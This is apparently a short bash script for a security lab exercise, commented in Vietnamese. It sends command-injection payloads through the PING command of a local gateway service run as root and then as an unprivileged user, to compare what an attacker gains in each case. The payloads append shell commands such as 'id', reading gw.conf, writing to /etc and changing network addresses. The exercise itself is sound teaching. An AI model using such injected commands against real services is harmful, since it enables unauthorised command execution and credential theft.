#!/bin/bash
# Lab 10.1: cùng lỗi chèn lệnh ở PING, chạy gw10 bằng root rồi bằng user gw. Kẻ tấn công làm được gì? Chạy: sudo bash impact.sh
cd "$(dirname "$0")"; rm -f /etc/gw-test
attack=("AUTH s3cret-adm1n" "STATUS"
        "PING 127.0.0.1 >/dev/null; id"
        "PING 127.0.0.1 >/dev/null; cat gw.conf 2>&1"
        "PING 127.0.0.1 >/dev/null; touch /etc/gw-test 2>&1 && echo da ghi /etc"
        "PING 127.0.0.1 >/dev/null; ip addr add 10.99.99.1/32 dev lo 2>&1 && echo da doi dia chi mang")
for who in root gw; do
  opt=""; [ $who = gw ] && opt="-u gw"
  echo "=== gw10 $opt (bản gốc, PING qua /bin/sh)"
  ./gw10 $opt > /tmp/gw10.log 2>&1 & pid=$!; sleep 0.5
  head -1 /tmp/gw10.log
  python3 adm.py 7000 "${attack[@]}"
  kill $pid; wait $pid 2>/dev/null; rm -f /etc/gw-test; ip addr del 10.99.99.1/32 dev lo 2>/dev/null
done
